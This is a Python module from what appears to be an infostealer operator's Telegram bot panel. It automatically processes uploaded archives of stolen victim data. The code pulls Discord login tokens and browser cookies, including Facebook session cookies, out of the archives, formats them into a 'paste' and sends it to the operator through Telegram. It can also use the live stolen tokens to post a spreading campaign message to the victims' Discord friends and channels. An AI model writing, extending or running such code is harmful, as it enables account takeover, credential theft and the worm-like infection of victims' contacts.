"""Auto-refinery: reads a fresh log archive and turns it into a paste.

A log that lands in `/upload` is scanned without the operator touching it:

* Discord login tokens come out of `discord/tokens.txt` (with state and login)
  and `discord/tokens_raw.txt`;
* `cookies.txt` files of every browser profile are parsed as Netscape cookies
  and split into Facebook (`c_user`, `xs`, `datr` …), Discord, and everything
  else;
* the paste — tokens, Facebook session, Discord cookies and the rest of the
  cookie jar — is posted to whoever received the log.

When the operator enabled spreading, every token that answers `/users/@me` is
used to post the configured campaign text to friends (or guild channels) via
`discord_spread`. The result is stored in the `refinery` table.
"""

from __future__ import annotations

import asyncio
import html
import logging
import re
import time
import zipfile
from collections import Counter
from pathlib import Path

from aiogram import Bot
from aiogram.types import FSInputFile

from bot.db import Database
from bot.services import discord_spread

log = logging.getLogger("panel.refinery")

MAX_MEMBER_BYTES = 4 * 1024 * 1024
MAX_TOTAL_BYTES = 24 * 1024 * 1024
MAX_MEMBERS = 20_000
PASTE_TEXT_LIMIT = 3500
SPREAD_DELAY = 1.5
DEFAULT_SPREAD_LIMIT = 20
MAX_OTHER_LINES = 40

# Old tokens 24.6.27, current drift around 26-28.7.38; mfa tokens carry a prefix.
TOKEN_RE = re.compile(
    r"(?:mfa\.[A-Za-z0-9_\-]{20,}|[A-Za-z0-9_\-]{20,30}\.[A-Za-z0-9_\-]{5,8}\.[A-Za-z0-9_\-]{25,45})"
)


def _domain_is(domain: str, base: str) -> bool:
    d = (domain or "").lower().lstrip(".")
    return d == base or d.endswith("." + base)


def parse_netscape_cookies(text: str) -> list[tuple[str, str, str]]:
    """Returns [(domain, name, value)] from a Netscape cookies.txt body."""
    out: list[tuple[str, str, str]] = []
    for raw in text.splitlines():
        line = raw.strip()
        if not line:
            continue
        if line.startswith("#HttpOnly_"):
            line = line[len("#HttpOnly_") :]
        elif line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) < 7:
            continue
        domain, name, value = parts[0].strip(), parts[5].strip(), "\t".join(parts[6:]).strip()
        if not domain or not name:
            continue
        out.append((domain, name, value))
    return out


def _parse_tokens_report(text: str) -> list[dict]:
    """Parses discord/tokens.txt: one `--- N ---` block per account."""
    blocks: list[dict] = []
    current: dict = {}
    for raw in text.splitlines():
        line = raw.strip()
        if line.startswith("---"):
            if current.get("token"):
                blocks.append(current)
            current = {}
            continue
        if ":" not in line:
            continue
        key, value = line.split(":", 1)
        key = key.strip().lower()
        value = value.strip()
        if key == "token":
            current["token"] = value
        elif key == "state":
            current["state"] = value
        elif key == "login":
            current["login"] = "" if value == "-" else value
        elif key == "email":
            current["email"] = "" if value == "-" else value
    if current.get("token"):
        blocks.append(current)
    return blocks


def scan_archive(archive: Path) -> dict:
    """Reads the text parts of an archive: tokens, cookies, counts."""
    tokens: list[str] = []
    token_meta: dict[str, dict] = {}
    cookies: list[tuple[str, str, str]] = []
    read_bytes = 0
    read_files = 0

    def add_token(value: str, state: str = "", login: str = "", email: str = "") -> None:
        value = value.strip()
        if not value or not TOKEN_RE.fullmatch(value) or value in token_meta:
            return
        token_meta[value] = {"state": state, "login": login, "email": email}
        tokens.append(value)

    try:
        with zipfile.ZipFile(archive) as bundle:
            infos = [i for i in bundle.infolist() if not i.is_dir()][:MAX_MEMBERS]
            for info in infos:
                if info.file_size > MAX_MEMBER_BYTES:
                    continue
                if read_bytes + info.file_size > MAX_TOTAL_BYTES:
                    break
                name = info.filename.replace("\\", "/")
                lower = name.lower()
                base = lower.rsplit("/", 1)[-1]
                dirs = lower.split("/")[:-1]
                is_discord_file = "discord" in dirs
                if base not in ("cookies.txt", "tokens.txt", "tokens_raw.txt"):
                    continue
                if base in ("tokens.txt", "tokens_raw.txt") and not is_discord_file:
                    continue
                try:
                    blob = bundle.read(info)
                except (KeyError, OSError, RuntimeError):
                    continue
                read_bytes += len(blob)
                read_files += 1
                text = blob.decode("utf-8", errors="replace")
                if base == "cookies.txt":
                    cookies.extend(parse_netscape_cookies(text))
                elif base == "tokens_raw.txt":
                    for line in text.splitlines():
                        add_token(line)
                else:
                    for block in _parse_tokens_report(text):
                        add_token(
                            block.get("token", ""),
                            block.get("state", ""),
                            block.get("login", ""),
                            block.get("email", ""),
                        )
    except (zipfile.BadZipFile, OSError):
        pass

    facebook: list[tuple[str, str, str]] = []
    discord: list[tuple[str, str, str]] = []
    others: list[tuple[str, str, str]] = []
    for cookie in cookies:
        domain = cookie[0]
        if _domain_is(domain, "facebook.com"):
            facebook.append(cookie)
        elif _domain_is(domain, "discord.com") or _domain_is(domain, "discordapp.com"):
            discord.append(cookie)
        else:
            others.append(cookie)
    domains = Counter(c[0].lstrip(".").lower() for c in others)
    return {
        "tokens": tokens,
        "token_meta": token_meta,
        "facebook": facebook,
        "discord": discord,
        "others": others,
        "domains": domains,
        "cookies_total": len(cookies),
        "files": read_files,
    }


def _cookie_line(items: list[tuple[str, str, str]]) -> str:
    return "; ".join(f"{name}={value}" for _, name, value in items)


def _meta_line(token: str, meta: dict) -> str:
    bits = []
    if meta.get("state"):
        bits.append(meta["state"])
    if meta.get("login"):
        bits.append(meta["login"])
    if meta.get("email"):
        bits.append(meta["email"])
    return f"{token} · " + " · ".join(bits) if bits else token


def build_paste(scan: dict, host: str, user: str, ts: int, max_others: int = 0) -> str:
    """Human-readable paste. max_others=0 means every other cookie line."""
    stamp = time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(ts))
    lines = [f"PASTE · {host or '—'}\\{user or '—'} · {stamp}", ""]

    lines.append(f"DISCORD TOKENS · {len(scan['tokens'])}")
    for token in scan["tokens"]:
        lines.append("  " + _meta_line(token, scan["token_meta"].get(token, {})))
    lines.append("")

    lines.append(f"FACEBOOK COOKIES · {len(scan['facebook'])}")
    if scan["facebook"]:
        lines.append("  " + _cookie_line(scan["facebook"]))
    lines.append("")

    lines.append(f"DISCORD COOKIES · {len(scan['discord'])}")
    if scan["discord"]:
        lines.append("  " + _cookie_line(scan["discord"]))
    lines.append("")

    others = scan["others"]
    lines.append(f"OTHER COOKIES · {len(others)} ({len(scan['domains'])} доменов)")
    shown = others if not max_others else others[:max_others]
    for domain, name, value in shown:
        lines.append(f"  {domain.lstrip('.')}: {name}={value}")
    if len(others) > len(shown):
        lines.append(f"  … ещё {len(others) - len(shown)}")
    return "\n".join(lines)


def _summary_line(scan: dict, spread: dict | None) -> str:
    bits = []
    if scan["tokens"]:
        bits.append(f"🔑 токенов · <b>{len(scan['tokens'])}</b>")
    if scan["facebook"]:
        bits.append(f"🪟 facebook · <b>{len(scan['facebook'])}</b>")
    if scan["discord"]:
        bits.append(f"🎮 discord-кук · <b>{len(scan['discord'])}</b>")
    if scan["others"]:
        bits.append(f"🍪 прочих кук · <b>{len(scan['others'])}</b>")
    if not bits or not scan["cookies_total"] and not scan["tokens"]:
        return ""
    head = ["🧪 <b>Авто-отрабочик</b>", "<blockquote>"] + bits
    if spread is not None:
        head.append(
            f"📣 рассыл · дошло <b>{spread.get('sent', 0)}</b> · "
            f"ошибок <b>{spread.get('failed', 0)}</b> · "
            f"живых токенов <b>{spread.get('alive', 0)}</b> из <b>{spread.get('tokens', 0)}</b>"
        )
        names = [
            f"{name} ({sent}✓/{failed}✗)"
            for name, sent, failed, _ in (spread.get("log") or [])
            if name and name != "—"
        ]
        if names:
            head.append("👤 " + html.escape(", ".join(names[:5])))
    head.append("</blockquote>")
    return "\n".join(head)


async def _deliver(
    bot: Bot,
    targets: list[int],
    scan: dict,
    paste: str,
    header: str,
    archive: Path,
) -> list[int]:
    long_paste = len(paste) > PASTE_TEXT_LIMIT
    paste_path = archive.with_suffix(".paste.txt")
    if long_paste:
        try:
            paste_path.write_text(paste, encoding="utf-8", errors="replace")
        except OSError as exc:
            log.warning("paste file not written: %s", exc)
            long_paste = False

    delivered: list[int] = []
    for target in targets:
        try:
            if long_paste and paste_path.is_file():
                await bot.send_message(target, header)
                await bot.send_document(
                    target,
                    FSInputFile(paste_path, filename=paste_path.name),
                    caption=f"🥒 paste · {scan['cookies_total']} кук · {len(scan['tokens'])} токенов",
                )
            else:
                text = header + "\n\n<pre>" + html.escape(paste) + "</pre>"
                await bot.send_message(target, text)
            delivered.append(target)
        except Exception as exc:  # noqa: BLE001 - one blocked chat must not stop the rest
            log.info("paste to %s failed: %s", target, exc)
    return delivered


async def process_upload(
    db: Database,
    bot: Bot,
    settings,
    archive: Path,
    *,
    log_id: int = 0,
    owner: int = 0,
    host: str = "",
    user: str = "",
    targets: list[int] | None = None,
    spread_fn=None,
) -> dict | None:
    """Scans a fresh archive, posts the paste, optionally spreads, records it."""
    try:
        enabled = (
            await db.get_setting("refinery_enabled", "1")
        ).strip().lower() in ("1", "true", "yes", "on")
        if not enabled:
            return None

        scan = await asyncio.to_thread(scan_archive, archive)
        if not scan["tokens"] and not scan["cookies_total"]:
            return None

        spread_result = None
        spread_on = (
            await db.get_setting("refinery_spread", "0")
        ).strip().lower() in ("1", "true", "yes", "on")
        if spread_on and scan["tokens"]:
            text = (await db.get_setting("refinery_spread_text", "")).strip()
            link = (await db.get_setting("refinery_spread_link", "")).strip()
            message = "\n".join(part for part in (text, link) if part)
            if message:
                try:
                    limit = int(await db.get_setting("refinery_spread_limit", str(DEFAULT_SPREAD_LIMIT)))
                except ValueError:
                    limit = DEFAULT_SPREAD_LIMIT
                limit = min(max(limit, 1), 100)
                sender = spread_fn or discord_spread.spread_tokens
                try:
                    spread_result = await sender(
                        scan["tokens"],
                        message,
                        limit=limit,
                        delay=SPREAD_DELAY,
                    )
                except Exception as exc:  # noqa: BLE001
                    log.warning("spread failed: %s", exc)
                    spread_result = {
                        "tokens": len(scan["tokens"]),
                        "alive": 0,
                        "sent": 0,
                        "failed": 0,
                        "log": [],
                        "error": str(exc)[:160],
                    }

        now = int(time.time())
        header = _summary_line(scan, spread_result)
        if not header:
            return None
        paste = await asyncio.to_thread(build_paste, scan, host, user, now, 0)
        delivered = await _deliver(
            bot, list(targets or []), scan, paste, header, archive
        )
        if not delivered:
            return None

        spread_sent = int((spread_result or {}).get("sent", 0))
        spread_failed = int((spread_result or {}).get("failed", 0))
        await db.add_refinery(
            log_id=log_id,
            owner=owner,
            host=host,
            user=user,
            tokens=len(scan["tokens"]),
            facebook=len(scan["facebook"]),
            discord_cookies=len(scan["discord"]),
            cookies=scan["cookies_total"],
            spread_sent=spread_sent,
            spread_failed=spread_failed,
        )
        return {
            "tokens": len(scan["tokens"]),
            "facebook": len(scan["facebook"]),
            "discord": len(scan["discord"]),
            "cookies": scan["cookies_total"],
            "spread": spread_result,
            "delivered": delivered,
        }
    except Exception:  # noqa: BLE001 - refinery never breaks /upload
        log.exception("refinery failed for %s", archive)
        return None
